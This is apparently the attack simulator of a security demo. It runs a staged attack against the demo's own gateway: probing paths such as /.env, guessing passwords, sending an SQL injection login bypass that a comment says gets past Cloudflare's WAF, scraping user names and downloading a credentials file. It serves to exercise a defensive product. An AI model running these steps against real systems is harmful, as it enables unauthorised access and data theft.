"""Staged attack for the live demo. Targets ONLY localhost or your own deployment (Rule 10).

Usage: python simulator/attack.py [--fast] [--after-seal] [--target http://localhost:8000 | public]
"""
import argparse
import re
import sys
import time
from urllib.parse import urlparse

import requests
from _target import auth_headers, resolve

ATTACKER_IP = "203.0.113.77"  # RFC 5737 documentation range (fake)
SCANNER_UA = "sqlmap/1.7-dev (demo)"
BROWSER_UA = "Mozilla/5.0 (X11; Linux x86_64; rv:130.0) Gecko/20100101 Firefox/130.0"
# passes Cloudflare's edge WAF in front of Render (verified), and our classifier still catches it
SQLI = {"username": "admin' OR '1'='1", "password": "x"}
C = {"r": "\033[91m", "g": "\033[92m", "y": "\033[93m", "b": "\033[94m", "m": "\033[95m", "d": "\033[2m", "x": "\033[0m"}


def say(color, text):
    print(f"{C[color]}{text}{C['x']}", flush=True)


def show(r, label=""):
    col = "g" if r.status_code < 300 else "y" if r.status_code < 400 else "r"
    size = len(r.content)
    print(f"  {C[col]}{r.status_code}{C['x']} {r.request.method:4} {urlparse(r.url).path:<32} {C['d']}{size}B {label}{C['x']}")
    return r


def main():
    ap = argparse.ArgumentParser()
    ap.add_argument("--target", default="http://localhost:8000")
    ap.add_argument("--fast", action="store_true", help="shorten pauses between stages")
    ap.add_argument("--after-seal", action="store_true", help="only repeat the SQLi (expect 403 once sealed)")
    a = ap.parse_args()
    base = resolve(a.target)
    pause = 0.2 if a.fast else 1.5
    s = requests.Session()
    s.headers.update({"X-Demo-Client-IP": ATTACKER_IP, "User-Agent": SCANNER_UA, **auth_headers()})
    get = lambda p, label="": show(s.get(base + p, timeout=30), label)  # noqa: E731

    def stage(n, title):
        time.sleep(pause)
        say("m", f"\n[{n}] {title}")

    if a.after_seal:
        say("m", "[6] Re-attack after seal: repeating the SQL injection login")
        r = show(s.post(base + "/login", data=SQLI, timeout=30))
        say("g" if r.status_code == 403 else "r", f"  → HTTP {r.status_code} {'(BLOCKED — door sealed)' if r.status_code == 403 else '(not blocked yet — seal the session first)'}")
        return

    say("b", f"Attacker {ATTACKER_IP} → {base}  (UA: {SCANNER_UA})")
    stage(1, "Recon: probing for sensitive paths")
    for p in ["/", "/admin", "/.env", "/phpmyadmin"]:
        get(p)

    stage(2, "Credential attack: guesses, then SQL injection login bypass")
    for pw in ["admin", "password123", "Welcome@1"]:
        show(s.post(base + "/login", data={"username": "admin", "password": pw}, timeout=30), f"admin/{pw}")
    r = show(s.post(base + "/login", data=SQLI, timeout=30), SQLI["username"])
    say("g" if "successful" in r.text.lower() else "y", "  → login bypass " + ("SUCCEEDED (attacker thinks they're in)" if "successful" in r.text.lower() else "unclear"))

    stage(3, "Explore: switching to a browser for manual exploration")
    s.headers["User-Agent"] = BROWSER_UA
    for p in ["/admin", "/admin/users", "/files"]:
        r = get(p)
    names = re.findall(r"<td>\d+</td><td>([^<]+)</td>", s.get(base + "/admin/users", timeout=30).text)
    if names:
        say("y", f"  → found employees: {', '.join(names[:4])}…")

    stage(4, "Exfiltrate: downloading sensitive files")
    pdf = get("/files/f1/download", label="Vendor_Specs_2026.pdf")
    txt = get("/files/f3/download", label="internal_credentials_backup.txt")
    say("y", f"  → stole {len(pdf.content)} B PDF + {len(txt.content)} B credentials file")

    stage(5, "Attacker opens the stolen files on their own machine (viewer follows embedded links)")
    urls = re.findall(rb"https?://[^\s)>\"']+/c/[A-Za-z0-9_\-]+(?:\.pdf|\.png)?", pdf.content + b"\n" + txt.content)
    for u in dict.fromkeys(x.decode() for x in urls):
        if urlparse(u).hostname != urlparse(base).hostname:
            say("r", f"  skipping URL outside the target {u}")
            continue
        show(s.get(u, timeout=30), "(canary)")
    if not urls:
        say("r", "  no embedded URL found in the stolen files")

    say("b", "\nAttack complete. Now: Generate Rules → Apply & Seal on the dashboard, then run:  python simulator/attack.py --after-seal")


if __name__ == "__main__":
    try:
        main()
    except requests.ConnectionError:
        say("r", "Cannot reach the gateway on localhost:8000 — is it running?")
        sys.exit(1)
